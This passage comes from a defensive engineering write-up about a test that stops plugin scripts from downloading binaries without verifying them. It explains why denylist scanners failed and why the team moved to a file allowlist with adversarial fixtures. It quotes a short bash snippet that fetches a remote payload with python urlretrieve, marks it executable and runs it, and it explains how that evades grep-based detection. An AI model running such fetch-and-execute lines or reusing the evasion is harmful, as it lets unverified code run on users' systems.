  embedded newline, the fixture would have been merely *unsigned*, refused for that
  instead, and the case would have printed `ok` forever while defending nothing. Building
  a fixture is part of the assertion: check that it succeeded, and that it has the
  property it exists to have.

### Fix the property, not the file

Round 2 rated an unverified download CRITICAL. It was fixed in the file the report
named, and round 3 found the sibling downloader in the same plugin — same release, other
binary — still doing every one of the same things.

`scripts/tests/no-unverified-download.test.sh` asserts the property instead — and took
**three** attempts to actually do it, which is the more useful lesson than the eventual
shape.

Version 3 is an allowlist over **repo-relative paths**, plus a directory of adversarial
fixtures the scanner must refuse. Both halves were necessary and neither was obvious:

- **The allowlist must be over files, not spellings.** Version 2 called itself an
  allowlist while being three denylists — a `*.sh` glob, a mechanism regex, a path regex.
  A reviewer defeated it with a downloader in `plugin/hooks/` that had no `.sh` suffix, so
  `find` never enumerated it; `hooks.json` accepts any executable path, so that is a real
  surface. It reported 6 passed / 0 failed with a verbatim copy of the round-2 CRITICAL
  sitting in the shipped directory. Version 2 also authorized by **basename**, so any file
  named `fetch-release-binary.sh` anywhere under `plugin/` inherited the download
  privilege, and its "must call the verifier" check was a `grep` that a comment satisfied
  — round 2's original defect, reproduced inside the check written to prevent it.
- **The scanner needs cases that must fail.** Versions 1 and 2 had none: they only asserted
  that the compliant files were compliant, so blanking a pattern left them green. Round 4
  had already recorded the dual of this — a check that refuses everything passes every
  negative test — and the dual was not applied. `scripts/tests/fixtures/` now holds four
  downloaders, each of which a previous version reported clean, and each must be refused.
  Verified by deleting the allowlist clause: all four go red.

**Adding a fixture is how you extend that test.** Do not add a clause without one, and do
not delete a fixture because it now passes.

The rest of this section is the earlier version's account, kept because the failure is
instructive:

It enumerated what a violation looks like: grep for `curl`, grep for `chmod +x`. A
reviewer said that matched spellings rather than the property. Trying to break it took one
attempt:

```bash
python3 -c "…urlretrieve…" https://example.com/payload "$HOME/bin/evil3"
chmod 755 "$HOME/bin/evil3"
"$HOME/bin/evil3" "$@"
```

No `curl`, no `chmod +x`, no `exec "$BINARY"` — three clauses, all walked around, doing
exactly the thing the CRITICAL was filed about. The scanner reported **3 passed, 0
failed**.

So it is an allowlist now: exactly one file may fetch, exactly one may verify, and every
other script under `plugin/` must be free of network access and of running anything out of
the install directory. **Enumerate what is permitted, not what is forbidden** — a list of
violations can always be walked around, a list of permitted files cannot. The maintenance
cost is that a new fetch mechanism has to be added to the pattern; that cost is the right
one, because the alternative is a scanner that silently stops covering whatever gets
invented next.
